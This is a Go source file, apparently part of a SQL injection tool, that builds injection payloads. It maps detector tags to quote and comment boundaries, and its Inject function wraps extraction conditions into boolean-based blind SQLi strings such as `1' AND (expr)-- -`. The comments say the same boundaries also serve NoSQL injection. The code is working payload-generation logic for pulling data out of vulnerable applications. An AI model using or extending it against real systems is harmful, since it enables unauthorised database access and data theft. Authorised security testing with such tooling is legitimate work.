package payload

// Boundary is the syntactic context an injection sits in: what has to close
// before SQL of our own is valid, and how the remainder of the original statement
// is neutralised.
//
// It is shared by detection and extraction on purpose. Detection confirms an
// injectable point with a payload that already contains the boundary
// (`1' AND 1=1-- -`); if extraction then prepends the boundary again it produces
// `1' AND 1=1-- -' AND ...`, which is a syntax error and reads as "false" forever.
type Boundary struct {
	Prefix  string // "`", `"`, `')`, ... (empty for a numeric context)
	Comment string // "-- -", "#", "" for dialects without a line comment
}

// TagFor maps a detector boundary tag back to its components.
func TagFor(tag string) Boundary {
	switch tag {
	case "double-quote", "dq-and":
		return Boundary{Prefix: `"`, Comment: "-- -"}
	case "single-quote", "sq-paren", "quote-and":
		return Boundary{Prefix: "'", Comment: "-- -"}
	case "sq-bracket":
		return Boundary{Prefix: "')", Comment: "-- -"}
	case "numeric":
		return Boundary{}
	}
	return Boundary{Comment: "-- -"}
}

// Inject builds the payload for an extraction expression.
//
// SQLi writes `1' AND (expr)-- -`; NoSQLi writes `1' AND expr AND '1'='1`. Both
// keep the original value, so a target that needs the row to exist still renders
// a page for the oracle to compare.
func (b Boundary) Inject(original, cond string) string {
	if cond == "" {
		return original + b.Prefix + b.Comment
	}
	return original + b.Prefix + " AND (" + cond + ")" + b.Comment
}
